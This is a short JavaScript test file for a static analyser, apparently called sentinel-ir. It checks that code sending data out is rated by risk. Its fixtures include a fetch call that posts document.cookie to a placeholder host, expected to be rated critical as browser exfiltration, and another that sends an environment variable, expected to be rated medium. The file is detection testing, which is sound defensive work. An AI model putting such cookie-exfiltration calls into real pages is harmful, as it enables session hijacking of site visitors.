"use strict";

// sentinel-ir 0.5.22: page cookies sent out are critical, and a folder scan says why.
const { test } = require("node:test");
const assert = require("node:assert/strict");
const SentinelIR = require("sentinel-ir");
const { compress } = require("sentinel-ir");
const { summaryEntry } = require("../src/analyze");

test("folder summary names browser_exfiltration for page cookies sent out", async () => {
    const code = "fetch('https://x.example', { method: 'POST', body: document.cookie });\n";
    const entry = summaryEntry("a.js", compress(await SentinelIR.analyzeAsync(code, { language: "javascript" })));
    assert.equal(entry.risk, "critical");
    assert.match(JSON.stringify(entry), /browser_exfiltration/);
});

test("one fixed environment key sent out stays medium", async () => {
    const code = "const out = [];\nout.push(process.env.APP_REGION);\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(out) });\n";
    const entry = summaryEntry("b.js", compress(await SentinelIR.analyzeAsync(code, { language: "javascript" })));
    assert.equal(entry.risk, "medium");
});
